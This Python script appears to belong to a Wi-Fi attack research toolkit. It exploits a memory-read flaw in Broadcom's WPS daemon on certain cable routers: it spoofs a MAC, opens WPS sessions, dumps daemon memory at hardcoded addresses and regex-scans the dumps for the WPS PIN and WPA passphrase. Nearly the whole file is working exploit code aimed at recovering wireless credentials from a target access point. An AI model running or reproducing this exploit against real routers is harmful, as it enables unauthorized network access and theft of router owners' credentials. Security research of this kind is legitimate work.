#!/usr/bin/env python3
"""Walk wps_monitor's static .bss and hunt for the WPS PIN and the WPA PSK.

Why this and not the heap grind: `wps_device_pin` and the configured PSK are
read from nvram by `wpsap_readConfigure()` and handed to `wps_init()`. On this
build the resulting WPS context is *static*, not malloc'd -- `frags_received`
sits at the fixed KSEG0 address 0x81f0cfac, which is only possible if
`apEapState` is embedded in a .bss object. Anything the daemon copied out of
nvram therefore has a fixed address within a few KB of it.

`mc_dev` (frags+0x830) points at the WLAN/toad context in the 0x84xxxxxx heap.
That is what probe_grind.py walked for six hours and it only ever produced DNS
queue structures -- wrong arena, wrong object.

Scan layout per chunk (Reader, from probe_dump):

    reset  -> totals zeroed
    stage1 -> total_received = 0x808
    stage2 -> next_frag = target-1398, frag_size = 1398+len
    FACK   -> daemon sends len bytes from target

Walk ascending. `sendNextFrag` writes a 32-byte EAPOL header at target-32, so
an ascending walk only ever clobbers bytes already captured.

usage:
  uv run python ..\\research\\wpsplinter\\probe_bss_scan.py 0c:b9:37:xx:xx:xx \
      --ssid 178FDF --channel 6 --start 0x81f0b000 --chunks 24 --length 1024
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import re
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_dump import FRAG_MAX, Reader  # noqa: E402
from probe_captures import capture_path  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402
from wifit3.wpsplinter.keys import extract_keys  # noqa: E402

# wps_monitor's .bss neighbourhood. frags_received is the anchor we can trust
# because it was confirmed by reading our own overflow back out of it.
FRAGS_ADDR = 0x81F0CFAC
DEFAULT_START = 0x81F0B000
DEFAULT_CHUNKS = 24
DEFAULT_LEN = 1024
HEAP_LO = 0x84000000
HEAP_HI = 0x86000000
MAX_CAPPED_LEN = 2048 - 1398

# Alphanumeric boundaries: an 8-digit run inside a hex string or a serial is
# not a PIN value, and the checksum alone accepts 1 in 10 random runs.
PIN_RE = re.compile(rb"(?<![0-9A-Za-z])([0-9]{8})(?![0-9A-Za-z])")
PIN_KEY_RE = re.compile(rb"(?i)(wps_device_pin|device_pin|dev_pin|wps_pin)")
PSK_RE = re.compile(rb"(?<![0-9a-fA-F])([0-9a-fA-F]{64})(?![0-9a-fA-F])")
# nvram-style printable blob: at least 8 chars, NUL-terminated, mostly text.
STR_RE = re.compile(rb"[\x20-\x7e]{8,64}\x00")
# Bytes of the previous chunk kept in front of the next one. A value that
# straddles a chunk boundary is only contiguous in the concatenation, and the
# longest thing we look for is a 64-hex PSK followed by a NUL.
OVERLAP = 96

# The build-time Broadcom PIN. It passes the checksum too, so it has to be
# tested first or its label can never be reached.
BCM_DEFAULT_PIN = "12345670"


def pin_checksum(first7: str) -> int:
    """WPS PIN checksum: alternating 3/1 weights over the first seven digits."""
    total = sum(int(d) * (3 if i % 2 == 0 else 1) for i, d in enumerate(first7))
    return (10 - total % 10) % 10


def pin_is_valid(pin: str) -> bool:
    return len(pin) == 8 and pin.isdigit() and pin_checksum(pin[:7]) == int(pin[7])


def passphrase_shape_ok(text: str) -> bool:
    """8..63 printable characters with at least one letter."""
    if not 8 <= len(text) <= 63:
        return False
    if any(not 0x20 <= ord(c) <= 0x7E for c in text):
        return False
    return bool(re.search(r"[A-Za-z]", text))


def nvram_key_shaped(text: str) -> bool:
    """Does this look like an nvram key name rather than a passphrase value?

    Bare snake_case strings are what this window is full of, but a real
    passphrase can have that shape too ("my_home_network"), so a match is a
    confidence downgrade, not a discard.
    """
    if re.fullmatch(r"[a-z0-9]+(?:_[a-z0-9]+)+", text):
        return True
    if re.match(r"^[a-z0-9_]+=", text):
        return True
    return bool(re.search(r"_(pin|psk|key|state|mode|enabled|type|addr|hwaddr|ssid)$",
                          text))


def passphrase_shaped(text: str) -> bool:
    """High-confidence passphrase shape: printable, a letter, not key-shaped."""
    return passphrase_shape_ok(text) and not nvram_key_shaped(text)


def scan_chunk(base: int, data: bytes) -> list[tuple[int, str, str, str]]:
    """Return (address, kind, value, note) hits inside one scan window.

    ``data`` may be a chunk with the previous chunk's tail prepended; ``base``
    must then be the address of its first byte.
    """
    hits: list[tuple[int, str, str, str]] = []

    for m in PIN_RE.finditer(data):
        pin = m.group(1).decode()
        addr = base + m.start()
        if pin == BCM_DEFAULT_PIN:
            hits.append((addr, "PIN", pin, "broadcom default"))
        elif pin_is_valid(pin):
            near_key = PIN_KEY_RE.search(data[max(0, m.start() - 64):m.end() + 64])
            note = "checksum ok (pin key nearby)" if near_key else "checksum ok (checksum only)"
            hits.append((addr, "PIN", pin, note))

    for m in PSK_RE.finditer(data):
        psk = m.group(1).decode().lower()
        addr = base + m.start()
        # A real hex PSK has no long run of one character and is not a
        # repeated short pattern; both show up in BSS as zero/ff padding.
        if len(set(psk)) < 8:
            continue
        if psk == psk[:16] * 4 or psk == psk[:8] * 8:
            continue
        hits.append((addr, "PSK", psk, "64-hex"))

    for m in STR_RE.finditer(data):
        s = m.group()[:-1]
        addr = base + m.start()
        text = s.decode("ascii", "replace")
        if not passphrase_shape_ok(text):
            continue
        note = "nvram-key shape" if nvram_key_shaped(text) else "passphrase-shaped"
        hits.append((addr, "STR", text, note))

    return hits


class ChunkScanner:
    """Scan a stream of chunks as if they were one contiguous buffer.

    Each chunk is scanned together with the tail of the one before it, so a
    value that straddles a chunk boundary still matches, and hits already
    reported from that tail are not reported twice.

    ``strict=True`` routes the accumulated chunks through the context-aware
    parser in :mod:`wifit3.wpsplinter.keys`: only nvram PSK variables, WLAN
    profiles, named/default PINs and (optionally) generic candidates are
    reported, instead of every printable string in the window.  The legacy
    loose scan remains the default for the old probe tests.
    """

    def __init__(self, overlap: int = OVERLAP, strict: bool = False,
                 ssid: str | None = None):
        self.overlap = overlap
        self.strict = strict
        self.ssid = ssid
        self.carry = b""
        self.seen: set[tuple[int, str, str]] = set()
        self.chunks: list[tuple[int, bytes]] = []
        self.seen_keys: set[tuple[str, str, str]] = set()

    def feed(self, addr: int, data: bytes) -> tuple[list[tuple[int, str, str, str]], int, bytes]:
        """Return (new hits, window base, scan window) for the chunk at ``addr``."""
        window = self.carry + data
        base = addr - len(self.carry)
        self.carry = window[-self.overlap:]
        if self.strict:
            self.chunks.append((addr, data))
            return self._strict_hits(), base, window
        fresh: list[tuple[int, str, str, str]] = []
        for hit in scan_chunk(base, window):
            key = (hit[0], hit[1], hit[2])
            if key in self.seen:
                continue
            self.seen.add(key)
            fresh.append(hit)
        return fresh, base, window

    def _strict_hits(self) -> list[tuple[int, str, str, str]]:
        fresh: list[tuple[int, str, str, str]] = []
        for key in extract_keys(self.chunks, ssid_hint=self.ssid):
            if key.address is None:
                continue
            ident = (key.kind, key.value, key.ssid or "")
            if ident in self.seen_keys:
                continue
            self.seen_keys.add(ident)
            kind = "PIN" if key.kind == "pin" else "PSK"
            note = f"{key.source} {key.confidence.name.lower()}"
            if key.ssid:
                note += f" ssid={key.ssid}"
            if key.name:
                note += f" {key.name}"
            fresh.append((key.address, kind, key.value, note))
        return fresh


def hit_rank(hit: tuple[int, str, str, str]) -> int:
    """Best candidates first: high-confidence PSK, default PIN, context PIN, rest."""
    _, kind, _, note = hit
    if kind == "PSK":
        return 0 if "high" in note else 1
    if kind == "PIN":
        if note == "broadcom default":
            return 0
        return 1 if "pin key nearby" in note else 2
    return 3


def render(base: int, data: bytes, addr: int, width: int = 48) -> str:
    off = addr - base - 16
    if off < 0 or off >= len(data):
        return ""
    window = data[off:off + width]
    hexs = " ".join(f"{b:02x}" for b in window)
    asc = "".join(chr(b) if 32 <= b < 127 else "." for b in window)
    return f"        0x{base + off:08x}  {hexs}\n        {'':10}  {asc}"


async def session_open(iface, ap, bssid, our_mac, transport, wait: float = 4.0,
                       debug: bool = False, reader: Reader | None = None):
    """Associate, enter WPS and hand back a Reader.

    When ``reader`` is given it is reseeded through ``session_started`` instead
    of a new one being built, so its id counter and dead flag follow the new
    WPS session while the caller keeps a single object to reason about.
    """
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    if not await assoc.associate(attempts=3):
        assoc.stop()
        return None, None, f"assoc failed: {assoc.fail_reason}"
    ident, wsc, early = await enter_wps(transport, send)
    if early is not None or wsc is None:
        assoc.stop()
        return None, None, f"no WPS session (early={early})"
    if reader is None:
        reader = Reader(transport, send, wait, print, session_id=wsc, debug=debug)
    else:
        reader.session_started(wsc)
    return assoc, reader, None


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    transport.start()

    start = args.start
    chunks: list[tuple[int, bytes]] = []
    all_hits: list[tuple[int, str, str, str]] = []

    try:
        assoc, reader, err = await session_open(iface, ap, bssid, our_mac, transport,
                                                args.wait, args.debug)
        if err:
            print(f"[-] {err}")
            return 1

        async def resession() -> bool:
            """Fresh association + WPS session, reseeding the existing Reader."""
            nonlocal assoc
            if assoc is not None:
                assoc.stop()
                assoc = None
            new_assoc, _, rerr = await session_open(iface, ap, bssid, our_mac, transport,
                                                    args.wait, args.debug, reader=reader)
            if rerr:
                print(f"[-] re-session failed: {rerr}")
                return False
            assoc = new_assoc
            print(f"[*] new WPS session (id={reader.tx_id})")
            return True

        if args.mcdev:
            # mc_dev sits at frags+0x830 and points at the WPS context, which is
            # where wps_init() copied the PIN and PSK out of nvram.
            if not await reader.ensure_clean(resession):
                print("[-] could not reach a clean session before mc_dev resolve")
                return 1
            try:
                tail = await reader.read(FRAGS_ADDR + 0x800, 64)
            except (RuntimeError, ValueError) as exc:
                print(f"[-] tail read refused: {exc}")
                return 1
            if not tail or len(tail) < 0x34:
                print("[-] could not read the struct tail for mc_dev")
                return 1
            start = int.from_bytes(tail[0x30:0x34], "big")
            print(f"[*] mc_dev = 0x{start:x} (tail read at 0x{FRAGS_ADDR + 0x800:x})")
            if args.offset:
                start += args.offset
                print(f"[*] offset +0x{args.offset:x} -> 0x{start:x}")
            if not HEAP_LO <= start < HEAP_HI:
                print(f"[-] mc_dev target 0x{start:x} is outside the WLAN heap "
                      f"(0x{HEAP_LO:x}..0x{HEAP_HI - 1:x}); stopping")
                return 1
            # Unwedge before moving on. A read leaves FRAGMENTING set with
            # frag_size = length; reset() sends a WPS_MSG under the threshold,
            # which clears next_frag_to_send and completes the stale
            # reassembly, zeroing the totals. That reset is a continuation of
            # the dirty state, so it leaves the current session spent (the
            # ~5 s timer ends it); ensure_clean() in the chunk loop reseeds
            # instead of reading on it.
            if await reader.reset() == "failed":
                print("[-] cleanup reset after the mc_dev read failed; "
                      "the next chunk will have to open a new session")
                reader.session_dead = True

        print(f"[*] scanning 0x{start:08x} for {args.chunks} x {args.length} bytes")
        scanner = ChunkScanner(strict=True, ssid=args.ssid)
        for i in range(args.chunks):
            target = start + i * args.length
            if target < FRAG_MAX or target + args.length > 0x100000000:
                print(f"[-] chunk {i} at 0x{target:x} is outside the readable range "
                      f"(0x{FRAG_MAX:x}..0xffffffff); stopping")
                break
            data = None
            for attempt in range(2):
                if attempt:
                    print(f"[*] retry chunk {i} after {args.retry_pause:.0f}s")
                    await asyncio.sleep(args.retry_pause)
                if not await reader.ensure_clean(resession):
                    print(f"[-] no clean session for chunk {i} (attempt {attempt})")
                    continue
                try:
                    data = await reader.read(target, args.length)
                except ValueError as exc:
                    print(f"[-] chunk {i} rejected: {exc}; stopping")
                    break
                except RuntimeError as exc:
                    print(f"[-] chunk {i} read refused: {exc}")
                    data = None
                if data:
                    break
                print(f"[-] chunk {i} read failed (attempt {attempt})")
            if not data:
                print(f"[-] chunk {i} at 0x{target:08x} failed; stopping")
                break

            chunks.append((target, data))
            new_hits, base, window = scanner.feed(target, data)
            for addr, kind, value, note in new_hits:
                all_hits.append((addr, kind, value, note))
                print(f"[+] {kind:<4} 0x{addr:08x}  {value}  ({note})")
                print(render(base, window, addr))
            if not new_hits:
                print(f"[.] 0x{target:08x}  {len(data)}B  clean")

        if chunks:
            out = capture_path("bss", args.ssid, start, when=str(int(time.time())))
            with open(out, "wb") as f:
                for _, d in chunks:
                    f.write(d)
            print(f"[=] saved {sum(len(d) for _, d in chunks)} bytes to {out}")

        print()
        if all_hits:
            print(f"[=] {len(all_hits)} candidate(s):")
            for addr, kind, value, note in sorted(all_hits, key=hit_rank):
                print(f"    0x{addr:08x}  {kind:<4}  {value}  ({note})")
        elif chunks:
            print("[=] no PIN/PSK candidates in this window")
            print("    (the filters are heuristics -- treat an empty result as "
                  "inconclusive, not as proof the window is clean)")
        else:
            print("[-] no chunks were read; no window was scanned")
        return 0 if len(chunks) == args.chunks else 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    global FRAGS_ADDR
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("bssid")
    p.add_argument("--ssid", default="")
    p.add_argument("--channel", type=int, default=6)
    p.add_argument("--mac", default="")
    p.add_argument("--frags", type=lambda s: int(s, 0), default=FRAGS_ADDR,
                   help="frags_received address for this build "
                        "(default 0x81f0cfac = EVW32C; CGA2121E r5714 = 0x823e0a5c)")
    p.add_argument("--start", type=lambda s: int(s, 0), default=DEFAULT_START)
    p.add_argument("--mcdev", action="store_true",
                   help="resolve mc_dev from the struct tail and scan the WPS context")
    p.add_argument("--offset", type=lambda s: int(s, 0), default=0,
                   help="bytes added to mc_dev before scanning")
    p.add_argument("--chunks", type=int, default=DEFAULT_CHUNKS)
    p.add_argument("--length", type=int, default=DEFAULT_LEN)
    p.add_argument("--wait", type=float, default=4.0)
    p.add_argument("--retry-pause", type=float, default=8.0,
                   help="seconds before the single retry after a failed session or read")
    p.add_argument("--debug", action="store_true")
    args = p.parse_args()
    FRAGS_ADDR = args.frags
    if not 1 <= args.length < 1398:
        p.error("--length must be between 1 and 1397")
    if args.chunks < 1:
        p.error("--chunks must be at least 1")
    if not args.mcdev:
        # Same reasoning as probe_dump: catch an impossible range before the
        # radio work starts, rather than on the chunk that happens to fall off
        # the end of the address space.
        if args.start < FRAG_MAX:
            p.error(f"--start must be at least 0x{FRAG_MAX:x}: "
                    "each read rewrites 32 bytes just below the target")
        end = args.start + args.chunks * args.length
        if end > 0x100000000:
            p.error(f"--start + --chunks x --length reaches 0x{end:x}, "
                    "past the 32-bit address space")
    if args.length > MAX_CAPPED_LEN:
        print(f"[*] note: --length {args.length} makes frag_size "
              f"{1398 + args.length} > 2048; some builds reject that at frag2 "
              "(use --length 512 on those)")
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
